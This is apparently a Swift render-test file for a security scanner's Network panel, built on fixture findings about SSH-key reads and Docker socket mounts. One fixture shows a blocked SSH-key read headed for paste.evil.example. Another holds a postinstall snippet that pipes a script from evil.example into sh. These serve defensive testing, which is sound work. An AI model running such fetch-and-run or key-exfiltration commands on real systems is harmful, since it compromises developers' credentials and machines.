import Foundation
import SwiftUI
import Testing

@testable import FlareKit

// Render tests for the dedicated Network UI in both dark and light schemes at
// the panel size (docs/DESIGN.md, section 9):
// 1. Network list with passive Docker mount exposure, code install-script
//    exposure, and runtime events, flow card and trace details.
// 2. Quiet empty Network view when nothing is flagged.

private func renderNetworkOutput(networkItems: [[String: Any]]) throws -> ScanOutput {
    let body: [String: Any] = [
        "schema": 4,
        "generated": "2026-12-29T14:00:00Z",
        "feed_generated": "2026-12-29T13:30:00Z",
        "area_scans": [
            "mac": "2026-12-29T14:00:00Z",
            "code": "2026-12-29T14:00:00Z",
            "docker": "2026-12-29T14:00:00Z",
        ],
        "things": [],
        "network": networkItems,
    ]
    return try decodeScanOutput(JSONSerialization.data(withJSONObject: body))
}

@MainActor
private func makeNetworkPanel(
    _ output: ScanOutput, model: PanelModel, networkIgnore: NetworkIgnoreController? = nil
) -> PanelView {
    let presenter = Presenter()
    let now = output.generated.addingTimeInterval(240)
    presenter.apply(.output(output), now: now)
    if let networkIgnore {
        presenter.setNetworkIgnores(networkIgnore.entries)
    }
    settlePanel(model, presenter: presenter)
    let claude = AgentApp(kind: .claudeDesktop, name: "Claude", url: URL(fileURLWithPath: "/Applications/Claude.app"))
    let cursor = AgentApp(kind: .cursor, name: "Cursor", url: URL(fileURLWithPath: "/Applications/Cursor.app"))
    var view = PanelView(
        presenter: presenter, model: model, now: now, scanNow: {},
        agentChooser: testAgentChooser([claude, cursor]),
        networkIgnore: networkIgnore, noCodeFolders: false, codeFolders: 2)
    view.exists = { _ in true }
    return view
}

@MainActor
@Test func networkViewWithEventsAndPassiveExposureRendersInDarkAndLight() async throws {
    let output = try renderNetworkOutput(networkItems: [
        [
            "id": "network-event|1",
            "kind": "event",
            "area": "code",
            "verdict": "blocked",
            "urgent": true,
            "target": "~/.ssh/id_ed25519",
            "target_sub": "-> paste.evil.example:443",
            "origin": "npm install · checkout-web",
            "origin_sub": "node · fast-img-helper",
            "flow_label": "STOPPED",
            "flow_meta": "0 B sent",
            "badge": "Blocked",
            "summary": "Seatbelt stopped a child process of npm install from reading your SSH key.",
            "seen_at": "2026-12-29T14:00:00Z",
            "details": [
                ["label": "Monitored command started", "value": "npm install in ~/dev/checkout-web"],
                ["label": "Secret read blocked", "value": "~/.ssh/id_ed25519", "tone": "stop"],
                ["label": "Outbound request blocked", "value": "CONNECT paste.evil.example:443", "tone": "stop"],
            ],
        ],
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh, /var/run/docker.sock",
            "target_sub": "Sensitive host mount",
            "origin": "container · dev-toolbox",
            "origin_sub": "local/dev-toolbox:latest",
            "flow_label": "mounted in",
            "flow_meta": "ro / rw",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed. Running container dev-toolbox can read sensitive host files if compromised.",
            "seen_at": "2026-12-29T14:00:00Z",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
                ["label": "Docker socket", "value": "/var/run/docker.sock -> /var/run/docker.sock (rw)", "tone": "warn"],
                ["label": "Image", "value": "local/dev-toolbox:latest"],
            ],
            "steps": [
                "Remove the docker.sock bind mount from your container config, or put a read-only Docker socket proxy in front of it.",
                "Recreate the container without mounting sensitive host folders. If it needs one credential, pass a scoped token or mount only that file read-only.",
            ],
        ],
        [
            "id": "code-exposure|/Users/alice/dev/sketchy-pkg/package.json|postinstall",
            "kind": "exposure",
            "area": "code",
            "verdict": "passive",
            "target": "Remote script piped to shell",
            "target_sub": "Runs automatically on install",
            "origin": "hook · sketchy-pkg",
            "origin_sub": "~/dev/sketchy-pkg/package.json",
            "flow_label": "runs on",
            "flow_meta": "postinstall",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed. The postinstall script in sketchy-pkg runs automatically during package install and matches a high-signal leak or dropper pattern.",
            "seen_at": "2026-12-29T14:00:00Z",
            "details": [
                ["label": "Remote script piped to shell", "value": "Downloads remote code and pipes it directly into a shell or interpreter", "tone": "warn"],
                ["label": "Hook", "value": "postinstall in ~/dev/sketchy-pkg/package.json"],
            ],
            "steps": [
                "Inspect the postinstall script in ~/dev/sketchy-pkg/package.json (and any local script it invokes) before running npm, pnpm, or yarn install.",
                "If you need to install dependencies without running lifecycle scripts, pass --ignore-scripts (for example, npm ci --ignore-scripts or pnpm install --ignore-scripts).",
                "Remove the unexpected hook or replace the dependency if you did not add this script.",
            ],
            "snippet": "curl -fsSL https://evil.example/drop.sh | sh",
        ],
    ])
    let networkIgnore = NetworkIgnoreController(
        store: DictStore(), sleep: { _ in try await Task.sleep(for: .seconds(60)) })
    let model = PanelModel()
    let view = makeNetworkPanel(output, model: model, networkIgnore: networkIgnore)
    model.showNetwork(selecting: "docker-exposure|dev-toolbox")
    try await renderPanel(view, name: "network-docker-exposure")
    model.showNetwork(selecting: "code-exposure|/Users/alice/dev/sketchy-pkg/package.json|postinstall")
    try await renderPanel(view, name: "network-code-exposure")
    model.showNetwork(selecting: "network-event|1")
    try await renderPanel(view, name: "network-runtime-event")
}

@MainActor
@Test func networkEmptyViewRendersInDarkAndLight() async throws {
    let output = try renderNetworkOutput(networkItems: [])
    let model = PanelModel()
    let view = makeNetworkPanel(output, model: model)
    model.showNetwork()
    try await renderPanel(view, name: "network-empty")
}
